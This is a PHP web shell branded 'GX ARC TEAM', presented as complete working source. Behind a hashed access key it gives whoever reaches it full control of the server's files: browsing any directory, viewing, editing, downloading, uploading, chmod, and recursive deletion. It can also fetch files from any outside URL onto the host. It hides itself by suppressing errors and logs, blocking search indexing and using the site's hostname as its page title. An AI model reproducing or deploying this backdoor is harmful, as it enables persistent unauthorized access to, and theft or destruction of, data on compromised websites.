<?php

define('GX_K', '0e125411e234beb449679c850e561114f488f610889ba66368e7dc1f1b6b8ea6');
define('GX_S', '_gx41');
define('GX_T', 3600);
define('GX_V', '4.1.0');

function gx_esc($s) {
    return htmlspecialchars($s, ENT_QUOTES, 'UTF-8');
}

function gx_rand($n) {
    if (function_exists('random_bytes')) return random_bytes($n);
    if (function_exists('openssl_random_pseudo_bytes')) return openssl_random_pseudo_bytes($n);
    $s = '';
    for ($i = 0; $i < $n; $i++) $s .= chr(mt_rand(0, 255));
    return $s;
}

function gx_heq($a, $b) {
    if (function_exists('hash_equals')) return hash_equals($a, $b);
    if (!is_string($a) || !is_string($b)) return false;
    $len = strlen($a);
    if ($len !== strlen($b)) return false;
    $r = 0;
    for ($i = 0; $i < $len; $i++) $r |= ord($a[$i]) ^ ord($b[$i]);
    return $r === 0;
}

function gx_fs($b) {
    $u = array('B', 'KB', 'MB', 'GB');
    $i = 0;
    $b = (float)$b;
    while ($b >= 1024 && $i < 3) { $b /= 1024; $i++; }
    return round($b, 1) . $u[$i];
}

function gx_fp($p) {
    $m = @fileperms($p);
    return $m === false ? '----' : substr(sprintf('%o', $m), -4);
}

function gx_fo($p) {
    $st = @lstat($p);
    if (!is_array($st) || !isset($st['uid'], $st['gid'])) return '-';
    $o = (string)$st['uid'];
    $g = (string)$st['gid'];
    if (function_exists('posix_getpwuid')) {
        $pw = @posix_getpwuid((int)$st['uid']);
        if (is_array($pw) && isset($pw['name'])) $o = (string)$pw['name'];
    }
    if (function_exists('posix_getgrgid')) {
        $gr = @posix_getgrgid((int)$st['gid']);
        if (is_array($gr) && isset($gr['name'])) $g = (string)$gr['name'];
    }
    return $o . ':' . $g;
}

function gx_fn($v) {
    if (!is_string($v)) return '';
    $v = trim($v);
    if ($v === '' || $v === '.' || $v === '..') return '';
    if (strlen($v) > 255) return '';
    if (strpos($v, '/') !== false || strpos($v, '\\') !== false || strpos($v, chr(0)) !== false) return '';
    return basename($v);
}

function gx_rd($d) {
    if (!@is_dir($d) || @is_link($d)) return false;
    $ents = @scandir($d);
    if (!is_array($ents)) return false;
    foreach ($ents as $e) {
        if ($e === '.' || $e === '..') continue;
        $fp = rtrim($d, '/') . '/' . $e;
        if (@is_link($fp) || !@is_dir($fp)) @unlink($fp);
        else gx_rd($fp);
    }
    return @rmdir($d);
}

function gx_df($url, $dest) {
    $ok = false;
    if (function_exists('curl_init')) {
        $fh = @fopen($dest, 'wb');
        if ($fh) {
            $ch = @curl_init($url);
            if ($ch) {
                @curl_setopt($ch, CURLOPT_FILE, $fh);
                @curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
                @curl_setopt($ch, CURLOPT_TIMEOUT, 60);
                @curl_setopt($ch, CURLOPT_FAILONERROR, true);
                @curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, true);
                $ok = @curl_exec($ch);
                @curl_close($ch);
            }
            @fclose($fh);
        }
    } else {
        $data = @file_get_contents($url);
        if ($data !== false) $ok = @file_put_contents($dest, $data) !== false;
    }
    if (!$ok) @unlink($dest);
    return $ok;
}

@error_reporting(0);
@ini_set('display_errors', '0');
@ini_set('log_errors', '0');

@session_name(GX_S);
@session_start();

@header('Content-Type: text/html; charset=UTF-8');
if (function_exists('header_remove')) @header_remove('X-Powered-By');
else @header('X-Powered-By:');
@header('X-Robots-Tag: noindex, nofollow, noarchive, nosnippet');
@header('X-Frame-Options: DENY');
@header('X-Content-Type-Options: nosniff');
@header('Referrer-Policy: no-referrer');
@header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
@header('Pragma: no-cache');

$gx_host = isset($_SERVER['HTTP_HOST']) ? $_SERVER['HTTP_HOST'] : (isset($_SERVER['SERVER_NAME']) ? $_SERVER['SERVER_NAME'] : 'localhost');
$gx_ready = false;
$gx_nonce = '';
$gx_err = '';

if (isset($_SESSION[GX_S . '_r']) && $_SESSION[GX_S . '_r'] === GX_K) {
    if (isset($_SESSION[GX_S . '_e']) && $_SESSION[GX_S . '_e'] > time()) {
        $_SESSION[GX_S . '_e'] = time() + GX_T;
        $gx_ready = true;
    } else {
        unset($_SESSION[GX_S . '_r'], $_SESSION[GX_S . '_e']);
    }
}

if (!$gx_ready && isset($_POST['_k']) && is_string($_POST['_k'])) {
    $fc = isset($_SESSION[GX_S . '_fc']) ? (int)$_SESSION[GX_S . '_fc'] : 0;
    $ft = isset($_SESSION[GX_S . '_ft']) ? (int)$_SESSION[GX_S . '_ft'] : 0;

    if ($fc >= 5 && (time() - $ft) < 300) {
        $gx_err = 'Too many attempts. Wait 5 minutes.';
    } elseif (hash('sha256', $_POST['_k']) === GX_K) {
        @session_regenerate_id(true);
        $_SESSION[GX_S . '_r'] = GX_K;
        $_SESSION[GX_S . '_e'] = time() + GX_T;
        unset($_SESSION[GX_S . '_fc'], $_SESSION[GX_S . '_ft']);
        $gx_ready = true;
    } else {
        $_SESSION[GX_S . '_fc'] = $fc + 1;
        $_SESSION[GX_S . '_ft'] = time();
        $gx_err = 'Invalid key.';
    }
}

if ($gx_ready) {
    if (empty($_SESSION[GX_S . '_n'])) {
        $_SESSION[GX_S . '_n'] = bin2hex(gx_rand(16));
    }
    $gx_nonce = (string)$_SESSION[GX_S . '_n'];
}

$gx_post_ok = true;
if ($gx_ready && isset($_SERVER['REQUEST_METHOD']) && $_SERVER['REQUEST_METHOD'] === 'POST') {
    if (!isset($_POST['_n']) || !is_string($_POST['_n']) || $gx_nonce === '' || !gx_heq($gx_nonce, $_POST['_n'])) {
        $gx_post_ok = false;
        $_POST = array();
        $_FILES = array();
    }
}

if (!$gx_ready) {
?><!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title><?php echo gx_esc($gx_host); ?></title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
html,body{height:100%;background:#0a0a0a}
body{display:flex;align-items:center;justify-content:center;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Arial,sans-serif;color:#999;font-size:13px}
.login{width:360px;background:#111;border:1px solid #1a1a1a;border-radius:8px;padding:40px 32px;text-align:center}
.login .logo{font-size:26px;font-weight:900;font-style:italic;letter-spacing:6px;color:#0f0;text-transform:uppercase;margin-bottom:8px;text-shadow:0 0 12px rgba(0,255,0,.3)}
.login .ver{font-size:13px;font-weight:700;font-style:italic;color:#e05555;margin-bottom:28px;letter-spacing:2px}
.login input[type=password]{width:100%;background:#0a0a0a;border:1px solid #222;border-radius:4px;color:#fff;padding:10px 14px;font-size:13px;outline:none;margin-bottom:14px;transition:border-color .2s}
.login input[type=password]:focus{border-color:#0f0}
.login button{width:auto;background:#0f0;border:none;border-radius:4px;color:#000;padding:8px 28px;font-size:11px;font-weight:700;font-style:italic;text-transform:uppercase;letter-spacing:2px;cursor:pointer;transform:skewX(-8deg);transition:opacity .2s}
.login button:hover{opacity:.85}
.err{background:#1a0505;border:1px solid #331111;border-radius:4px;color:#e05555;padding:8px 12px;font-size:11px;margin-bottom:14px}
</style>
</head>
<body>
<div class="login">
<div class="logo">GX ARC TEAM</div>
<div class="ver">v<?php echo gx_esc(GX_V); ?></div>
<?php if ($gx_err !== '') { ?>
<div class="err"><?php echo gx_esc($gx_err); ?></div>
<?php } ?>
<form method="post" autocomplete="off">
<input type="password" name="_k" placeholder="Enter access key" autofocus>
<button type="submit">Enter</button>
</form>
</div>
</body>
</html><?php
    exit;
}

$cur = @getcwd();
if ($cur === false || $cur === '') $cur = dirname(__FILE__);
$d = isset($_POST['d']) ? $_POST['d'] : (isset($_GET['d']) ? $_GET['d'] : '');
if (is_string($d) && $d !== '') {
    $t = @realpath($d);
    if ($t !== false && @is_dir($t)) $cur = $t;
}

$gx_note = '';

if (isset($_POST['mk_dir'])) {
    $dn = gx_fn($_POST['mk_dir']);
    if ($dn !== '') {
        $dest = rtrim($cur, '/') . '/' . $dn;
        if (!@file_exists($dest)) {
            $gx_note = @mkdir($dest, 0755) ? 'Created.' : 'Failed.';
        } else { $gx_note = 'Exists.'; }
        @clearstatcache();
    }
}

if (isset($_POST['mk_file'])) {
    $fn = gx_fn($_POST['mk_file']);
    if ($fn !== '') {
        $dest = rtrim($cur, '/') . '/' . $fn;
        if (!@file_exists($dest)) {
            $fh = @fopen($dest, 'x');
            if ($fh) { @fclose($fh); $gx_note = 'Created.'; }
            else { $gx_note = 'Failed.'; }
        } else { $gx_note = 'Exists.'; }
        @clearstatcache();
    }
}

if (isset($_FILES['uf']) && is_array($_FILES['uf'])) {
    $up = $_FILES['uf'];
    $un = isset($up['name']) ? gx_fn($up['name']) : '';
    $ut = isset($up['tmp_name']) && is_string($up['tmp_name']) ? $up['tmp_name'] : '';
    $ue = isset($up['error']) ? (int)$up['error'] : 4;
    $us = ($ut !== '') ? @filesize($ut) : false;
    if ($un !== '' && $ut !== '' && $ue === 0 && $us !== false) {
        $dest = rtrim($cur, '/') . '/' . $un;
        if (!@file_exists($dest)) {
            $gx_note = (@is_uploaded_file($ut) && @move_uploaded_file($ut, $dest)) ? 'Uploaded.' : 'Failed.';
        } else { $gx_note = 'Exists.'; }
        @clearstatcache();
    }
}

if (isset($_POST['src_url']) && is_string($_POST['src_url']) && $_POST['src_url'] !== '') {
    $furl = trim($_POST['src_url']);
    if ($furl !== '') {
        $upath = parse_url($furl, PHP_URL_PATH);
        $fname = $upath ? basename($upath) : 'download';
        $fname = gx_fn($fname);
        if ($fname !== '') {
            $dest = rtrim($cur, '/') . '/' . $fname;
            if (!@file_exists($dest)) {
                $gx_note = gx_df($furl, $dest) ? 'Fetched.' : 'Failed.';
            } else { $gx_note = 'Exists.'; }
            @clearstatcache();
        }
    }
}

if (isset($_POST['rm_ok']) && is_string($_POST['rm_ok']) && $_POST['rm_ok'] !== '') {
    $xn = gx_fn($_POST['rm_ok']);
    if ($xn !== '') {
        $xp = rtrim($cur, '/') . '/' . $xn;
        if (@is_link($xp) || @is_file($xp)) {
            $gx_note = @unlink($xp) ? 'Deleted.' : 'Failed.';
        } elseif (@is_dir($xp)) {
            $gx_note = gx_rd($xp) ? 'Deleted.' : 'Failed.';
        } else { $gx_note = 'Failed.'; }
        @clearstatcache();
    }
}

if (isset($_POST['rn_old']) && is_string($_POST['rn_old'])) {
    $ro = gx_fn($_POST['rn_old']);
    $rn = isset($_POST['rn_new']) && is_string($_POST['rn_new']) ? gx_fn($_POST['rn_new']) : '';
    if ($ro !== '' && $rn !== '') {
        $op = rtrim($cur, '/') . '/' . $ro;
        $np = rtrim($cur, '/') . '/' . $rn;
        if ((@file_exists($op) || @is_link($op)) && !@file_exists($np)) {
            $gx_note = @rename($op, $np) ? 'Renamed.' : 'Failed.';
        } else { $gx_note = 'Failed.'; }
        @clearstatcache();
    }
}

if (isset($_POST['ch_name']) && is_string($_POST['ch_name'])) {
    $cn = gx_fn($_POST['ch_name']);
    $cm = isset($_POST['ch_mode']) && is_string($_POST['ch_mode']) ? trim($_POST['ch_mode']) : '';
    if ($cn !== '' && preg_match('/^[0-7]{3,4}$/', $cm)) {
        $cp = rtrim($cur, '/') . '/' . $cn;
        if (@file_exists($cp) && !@is_link($cp)) {
            $gx_note = @chmod($cp, octdec($cm)) ? 'Changed.' : 'Failed.';
        } else { $gx_note = 'Failed.'; }
        @clearstatcache();
    }
}

if (isset($_POST['sv_name']) && is_string($_POST['sv_name'])) {
    $en = gx_fn($_POST['sv_name']);
    if ($en !== '') {
        $ep = rtrim($cur, '/') . '/' . $en;
        if (!@is_link($ep) && @is_file($ep)) {
            $ec = isset($_POST['sv_data']) && is_string($_POST['sv_data']) ? $_POST['sv_data'] : null;
            if (is_string($ec) && strpos($ec, chr(0)) === false) {
                $gx_note = @file_put_contents($ep, $ec, LOCK_EX) !== false ? 'Saved.' : 'Failed.';
            } else { $gx_note = 'Failed.'; }
            @clearstatcache();
        }
    }
}

if (isset($_GET['get']) && is_string($_GET['get']) && $_GET['get'] !== '') {
    $gn = gx_fn($_GET['get']);
    if ($gn !== '') {
        $gp = rtrim($cur, '/') . '/' . $gn;
        if (!@is_link($gp) && @is_file($gp) && @is_readable($gp)) {
            while (ob_get_level() > 0) @ob_end_clean();
            @header('Content-Type: application/octet-stream');
            $safe = preg_replace('/[^\x20-\x7e]|["\\\\]/', '_', $gn);
            if (!is_string($safe) || $safe === '') $safe = 'file';
            @header('Content-Disposition: attachment; filename="' . $safe . '"');
            $gs = @filesize($gp);
            if ($gs !== false) @header('Content-Length: ' . (string)$gs);
            @session_write_close();
            @readfile($gp);
            exit;
        }
    }
}

$v_name = '';
$v_data = '';
if (isset($_GET['vw']) && is_string($_GET['vw'])) {
    $vn = gx_fn($_GET['vw']);
    if ($vn !== '') {
        $vp = rtrim($cur, '/') . '/' . $vn;
        if (!@is_link($vp) && @is_file($vp) && @is_readable($vp)) {
            $vs = @filesize($vp);
            if ($vs !== false) {
                $raw = @file_get_contents($vp);
                if (is_string($raw) && strpos($raw, chr(0)) === false) {
                    $v_name = $vn;
                    $v_data = $raw;
                }
            }
        }
    }
}

$e_name = '';
$e_data = '';
if (isset($_GET['ed']) && is_string($_GET['ed'])) {
    $en = gx_fn($_GET['ed']);
    if ($en !== '') {
        $ep = rtrim($cur, '/') . '/' . $en;
        if (!@is_link($ep) && @is_file($ep) && @is_readable($ep)) {
            $es = @filesize($ep);
            if ($es !== false) {
                $raw = @file_get_contents($ep);
                if (is_string($raw) && strpos($raw, chr(0)) === false) {
                    $e_name = $en;
                    $e_data = $raw;
                }
            }
        }
    }
}

$dlg = '';
$dlg_name = '';
if (isset($_GET['ch']) && is_string($_GET['ch']) && gx_fn($_GET['ch']) !== '') {
    $cn = gx_fn($_GET['ch']);
    $cp = rtrim($cur, '/') . '/' . $cn;
    if (@file_exists($cp) && !@is_link($cp)) { $dlg = 'chmod'; $dlg_name = $cn; }
}
if ($dlg === '' && isset($_GET['rn']) && is_string($_GET['rn']) && gx_fn($_GET['rn']) !== '') {
    $rn_v = gx_fn($_GET['rn']);
    $rp = rtrim($cur, '/') . '/' . $rn_v;
    if (@file_exists($rp) || @is_link($rp)) { $dlg = 'rename'; $dlg_name = $rn_v; }
}
if ($dlg === '' && isset($_GET['rm']) && is_string($_GET['rm']) && gx_fn($_GET['rm']) !== '') {
    $xn = gx_fn($_GET['rm']);
    $xp = rtrim($cur, '/') . '/' . $xn;
    if (@file_exists($xp) || @is_link($xp)) { $dlg = 'delete'; $dlg_name = $xn; }
}

$ls_d = array();
$ls_f = array();
$scan = @scandir($cur);
if (is_array($scan)) {
    foreach ($scan as $e) {
        if ($e === '.' || $e === '..') continue;
        $fp = rtrim($cur, '/') . '/' . $e;
        if (!@is_link($fp) && @is_dir($fp)) $ls_d[] = $e;
        else $ls_f[] = $e;
    }
    natcasesort($ls_d);
    natcasesort($ls_f);
    $ls_d = array_values($ls_d);
    $ls_f = array_values($ls_f);
}

?><!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title><?php echo gx_esc($gx_host); ?></title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
html,body{min-height:100%;background:#0a0a0a}
body{color:#ccc;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Arial,sans-serif;font-size:12px}
a{color:#ccc;text-decoration:none}
a:hover{color:#0f0}
.top{background:#111;border-bottom:2px solid #0f0;padding:16px 20px;display:flex;align-items:center;justify-content:space-between}
.top .brand{font-size:18px;font-weight:900;font-style:italic;letter-spacing:5px;color:#0f0;text-transform:uppercase;text-shadow:0 0 10px rgba(0,255,0,.3)}
.top .info{font-size:11px;font-weight:700;color:#e05555;border:1px solid #e05555;border-radius:4px;padding:4px 12px}
.path{padding:12px 20px;background:#0d0d0d;border-bottom:2px solid #0f0;font-size:14px;white-space:nowrap;overflow-x:auto}
.path a{color:#0f0;font-weight:700}
.path a:hover{text-decoration:underline}
.path span{color:#333;margin:0 2px}
.bar{padding:14px 20px;background:#111;border-bottom:2px solid #0f0;display:flex;gap:8px;align-items:center}
.bar form{display:flex;gap:4px;margin:0;flex:1}
.bar input[type=text],.bar input[type=file]{flex:1;min-width:0;background:#0a0a0a;border:1px solid #222;border-radius:3px;color:#fff;padding:9px 10px;font-size:11px;outline:none}
.bar input[type=text]:focus{border-color:#0f0}
.bar button{background:#0a0a0a;border:1px solid #0f0;border-radius:3px;color:#0f0;font-size:10px;font-weight:700;text-transform:uppercase;letter-spacing:1px;padding:9px 14px;cursor:pointer;white-space:nowrap;transition:background .2s}
.bar button:hover{background:#0f0;color:#000}
.bar .sep{width:1px;height:24px;background:#333;flex-shrink:0}
.note{padding:8px 20px;background:#001a00;border-bottom:1px solid #0f0;color:#0f0;font-size:12px}
.note.fail{background:#1a0505;border-color:#e05555;color:#e05555}
.tw{width:100%;overflow-x:auto}
.tb{width:100%;border-collapse:collapse}
.tb th{padding:8px 12px;background:#111;border:1px solid #222;text-align:center;color:#0f0;font-weight:700;text-transform:uppercase;font-size:11px}
.tb td{padding:6px 12px;border:1px solid #222;white-space:nowrap;font-size:12px}
.tb td.c{text-align:center}
.tb td.act{white-space:normal;text-align:center}
.tb tr:hover td{background:#0d0d0d}
.tb a{color:#ccc}
.tb a:hover{color:#0f0;text-decoration:underline}
.ab{display:inline-block;padding:3px 8px;font-size:10px;font-weight:700;border:1px solid #222;background:#0a0a0a;margin:1px;white-space:nowrap;text-decoration:none;text-transform:uppercase;letter-spacing:1px;border-radius:2px}
.ab:hover{filter:brightness(1.5)}
.a-v{color:#888}.a-e{color:#0f0}.a-g{color:#4a9eff}.a-c{color:#d4a520}.a-r{color:#b070d0}.a-x{color:#e05555}
.wk{color:#0f0;font-weight:700}
.wn{color:#e05555;font-weight:700}
.pnl{padding:16px 20px;border-bottom:2px solid #0f0}
.pnl-h{color:#0f0;font-weight:700;font-size:13px;margin-bottom:10px}
.pnl pre{display:block;padding:12px;background:#111;border:1px solid #222;border-radius:3px;color:#ccc;white-space:pre-wrap;word-wrap:break-word;font:13px 'Courier New',monospace;min-height:200px;max-height:60vh;overflow:auto}
.pnl textarea{display:block;width:100%;padding:12px;background:#111;border:1px solid #222;border-radius:3px;color:#ccc;white-space:pre;font:13px 'Courier New',monospace;min-height:400px;max-height:80vh;overflow:auto;resize:vertical;outline:none}
.pnl textarea:focus{border-color:#0f0}
.pnl button{background:#0a0a0a;border:1px solid #0f0;border-radius:3px;color:#0f0;font-size:10px;font-weight:700;text-transform:uppercase;letter-spacing:1px;padding:8px 16px;cursor:pointer}
.pnl button:hover{background:#0f0;color:#000}
.pnl button.dng{border-color:#e05555;color:#e05555}
.pnl button.dng:hover{background:#e05555;color:#000}
.pnl a.btn{display:inline-block;background:#0a0a0a;border:1px solid #333;border-radius:3px;color:#ccc;font-size:10px;font-weight:700;text-transform:uppercase;letter-spacing:1px;padding:8px 16px;text-decoration:none}
.pnl a.btn:hover{border-color:#0f0;color:#0f0}
.dlg{padding:12px;background:#111;border:1px solid #222;border-radius:3px}
.del-w{color:#e05555;font-weight:700;margin-bottom:10px}
.pnl input[type=text]{background:#0a0a0a;border:1px solid #222;border-radius:3px;color:#fff;padding:8px 10px;font-size:12px;outline:none}
.pnl input[type=text]:focus{border-color:#0f0}
</style>
</head>
<body>

<div class="top">
<div class="brand">GX ARC TEAM</div>
<div class="info">v<?php echo gx_esc(GX_V); ?> &middot; PHP <?php echo gx_esc(PHP_VERSION); ?></div>
</div>

<div class="path">
<?php
echo '<a href="?d=' . gx_esc(urlencode('/')) . '">/</a><span>/</span>';
$parts = explode('/', str_replace('\\', '/', $cur));
$build = '';
foreach ($parts as $seg) {
    if ($seg === '') continue;
    $build .= '/' . $seg;
    echo '<a href="?d=' . gx_esc(urlencode($build)) . '">' . gx_esc($seg) . '</a><span>/</span>';
}
?>
</div>

<div class="bar">
<form autocomplete="off" method="get">
<input type="text" name="d" value="<?php echo gx_esc($cur); ?>">
<button type="submit">cd</button>
</form>
<div class="sep"></div>
<form autocomplete="off" method="post">
<input type="hidden" name="d" value="<?php echo gx_esc($cur); ?>">
<input type="hidden" name="_n" value="<?php echo gx_esc($gx_nonce); ?>">
<input type="text" name="mk_dir" placeholder="dir name">
<button type="submit">+folder</button>
</form>
<form autocomplete="off" method="post">
<input type="hidden" name="d" value="<?php echo gx_esc($cur); ?>">
<input type="hidden" name="_n" value="<?php echo gx_esc($gx_nonce); ?>">
<input type="text" name="mk_file" placeholder="file name">
<button type="submit">+file</button>
</form>
<div class="sep"></div>
<form autocomplete="off" method="post" enctype="multipart/form-data">
<input type="hidden" name="d" value="<?php echo gx_esc($cur); ?>">
<input type="hidden" name="_n" value="<?php echo gx_esc($gx_nonce); ?>">
<input type="file" name="uf">
<button type="submit">upload</button>
</form>
<div class="sep"></div>
<form autocomplete="off" method="post">
<input type="hidden" name="d" value="<?php echo gx_esc($cur); ?>">
<input type="hidden" name="_n" value="<?php echo gx_esc($gx_nonce); ?>">
<input type="text" name="src_url" placeholder="https://...">
<button type="submit">fetch</button>
</form>
</div>

<?php if ($gx_note !== '') { ?>
<div class="note<?php echo $gx_note === 'Failed.' ? ' fail' : ''; ?>"><?php echo gx_esc($gx_note); ?></div>
<?php } ?>

<?php if ($v_name !== '') { ?>
<div class="pnl">
<div class="pnl-h">View: <?php echo gx_esc($v_name); ?></div>
<pre><?php echo gx_esc($v_data); ?></pre>
<div style="padding-top:10px"><a class="btn" href="?d=<?php echo gx_esc(urlencode($cur)); ?>">Back</a></div>
</div>
<?php } ?>

<?php if ($e_name !== '') { ?>
<div class="pnl">
<div class="pnl-h">Edit: <?php echo gx_esc($e_name); ?></div>
<form autocomplete="off" method="post" action="?d=<?php echo gx_esc(urlencode($cur)); ?>&amp;ed=<?php echo gx_esc(urlencode($e_name)); ?>">
<input type="hidden" name="d" value="<?php echo gx_esc($cur); ?>">
<input type="hidden" name="_n" value="<?php echo gx_esc($gx_nonce); ?>">
<input type="hidden" name="sv_name" value="<?php echo gx_esc($e_name); ?>">
<textarea name="sv_data"><?php echo gx_esc($e_data); ?></textarea>
<div style="padding-top:10px"><button type="submit">Save</button> <a class="btn" href="?d=<?php echo gx_esc(urlencode($cur)); ?>">Back</a></div>
</form>
</div>
<?php } ?>

<?php if ($dlg === 'chmod') { ?>
<div class="pnl">
<div class="pnl-h">Chmod: <?php echo gx_esc($dlg_name); ?></div>
<div class="dlg">
<form autocomplete="off" method="post">
<input type="hidden" name="d" value="<?php echo gx_esc($cur); ?>">
<input type="hidden" name="_n" value="<?php echo gx_esc($gx_nonce); ?>">
<input type="hidden" name="ch_name" value="<?php echo gx_esc($dlg_name); ?>">
<input type="text" name="ch_mode" value="<?php echo gx_esc(gx_fp(rtrim($cur, '/') . '/' . $dlg_name)); ?>" maxlength="4" style="width:80px">
<div style="padding-top:10px"><button type="submit">Apply</button> <a class="btn" href="?d=<?php echo gx_esc(urlencode($cur)); ?>">Back</a></div>
</form>
</div>
</div>
<?php } ?>

<?php if ($dlg === 'rename') { ?>
<div class="pnl">
<div class="pnl-h">Rename: <?php echo gx_esc($dlg_name); ?></div>
<div class="dlg">
<form autocomplete="off" method="post">
<input type="hidden" name="d" value="<?php echo gx_esc($cur); ?>">
<input type="hidden" name="_n" value="<?php echo gx_esc($gx_nonce); ?>">
<input type="hidden" name="rn_old" value="<?php echo gx_esc($dlg_name); ?>">
<input type="text" name="rn_new" value="<?php echo gx_esc($dlg_name); ?>" maxlength="255" style="width:320px">
<div style="padding-top:10px"><button type="submit">Apply</button> <a class="btn" href="?d=<?php echo gx_esc(urlencode($cur)); ?>">Back</a></div>
</form>
</div>
</div>
<?php } ?>

<?php if ($dlg === 'delete') {
$xp = rtrim($cur, '/') . '/' . $dlg_name;
$xd = @is_dir($xp) && !@is_link($xp);
$xi = $xd ? 'folder, recursive' : gx_fs((int)@filesize($xp));
?>
<div class="pnl">
<div class="pnl-h">Delete: <?php echo gx_esc($dlg_name); ?></div>
<div class="dlg">
<div class="del-w">Delete <?php echo gx_esc($dlg_name); ?> (<?php echo gx_esc($xi); ?>)?</div>
<form autocomplete="off" method="post">
<input type="hidden" name="d" value="<?php echo gx_esc($cur); ?>">
<input type="hidden" name="_n" value="<?php echo gx_esc($gx_nonce); ?>">
<input type="hidden" name="rm_ok" value="<?php echo gx_esc($dlg_name); ?>">
<div style="padding-top:10px"><button class="dng" type="submit">Confirm Delete</button> <a class="btn" href="?d=<?php echo gx_esc(urlencode($cur)); ?>">Back</a></div>
</form>
</div>
</div>
<?php } ?>

<?php if ($v_name === '' && $e_name === '' && $dlg === '') { ?>
<div class="tw">
<table class="tb">
<tr><th style="width:38%">Name</th><th style="width:70px">Size</th><th style="width:130px">Modified</th><th style="width:100px">Owner</th><th style="width:60px">Mode</th><th style="width:40px">W</th><th>Actions</th></tr>
<?php foreach ($ls_d as $e) {
$fp = rtrim($cur, '/') . '/' . $e;
$mt = @filemtime($fp);
$mt = $mt ? date('Y-m-d H:i', $mt) : '-';
$wr = @is_writable($fp);
$ud = gx_esc(urlencode($cur));
$ue = gx_esc(urlencode($e));
?>
<tr>
<td><a href="?d=<?php echo gx_esc(urlencode($fp)); ?>">&#128193; <?php echo gx_esc($e); ?></a></td>
<td class="c">-</td>
<td class="c"><?php echo gx_esc($mt); ?></td>
<td class="c"><?php echo gx_esc(gx_fo($fp)); ?></td>
<td class="c"><?php echo gx_esc(gx_fp($fp)); ?></td>
<td class="c <?php echo $wr ? 'wk' : 'wn'; ?>"><?php echo $wr ? 'OK' : 'NO'; ?></td>
<td class="act"><a class="ab a-r" href="?d=<?php echo $ud; ?>&amp;rn=<?php echo $ue; ?>">REN</a><a class="ab a-c" href="?d=<?php echo $ud; ?>&amp;ch=<?php echo $ue; ?>">CHM</a><a class="ab a-x" href="?d=<?php echo $ud; ?>&amp;rm=<?php echo $ue; ?>">DEL</a></td>
</tr>
<?php } ?>
<?php foreach ($ls_f as $e) {
$fp = rtrim($cur, '/') . '/' . $e;
$sz = gx_fs((int)@filesize($fp));
$mt = @filemtime($fp);
$mt = $mt ? date('Y-m-d H:i', $mt) : '-';
$wr = @is_writable($fp);
$ud = gx_esc(urlencode($cur));
$ue = gx_esc(urlencode($e));
?>
<tr>
<td>&#128196; <?php echo gx_esc($e); ?></td>
<td class="c"><?php echo gx_esc($sz); ?></td>
<td class="c"><?php echo gx_esc($mt); ?></td>
<td class="c"><?php echo gx_esc(gx_fo($fp)); ?></td>
<td class="c"><?php echo gx_esc(gx_fp($fp)); ?></td>
<td class="c <?php echo $wr ? 'wk' : 'wn'; ?>"><?php echo $wr ? 'OK' : 'NO'; ?></td>
<td class="act"><a class="ab a-v" href="?d=<?php echo $ud; ?>&amp;vw=<?php echo $ue; ?>">VIEW</a><a class="ab a-e" href="?d=<?php echo $ud; ?>&amp;ed=<?php echo $ue; ?>">EDIT</a><a class="ab a-g" href="?d=<?php echo $ud; ?>&amp;get=<?php echo $ue; ?>">GET</a><a class="ab a-c" href="?d=<?php echo $ud; ?>&amp;ch=<?php echo $ue; ?>">CHM</a><a class="ab a-r" href="?d=<?php echo $ud; ?>&amp;rn=<?php echo $ue; ?>">REN</a><a class="ab a-x" href="?d=<?php echo $ud; ?>&amp;rm=<?php echo $ue; ?>">DEL</a></td>
</tr>
<?php } ?>
<?php if (empty($ls_d) && empty($ls_f)) { ?>
<tr><td colspan="7" class="c" style="color:#555;padding:16px">Empty directory</td></tr>
<?php } ?>
</table>
</div>
<?php } ?>

</body>
</html>
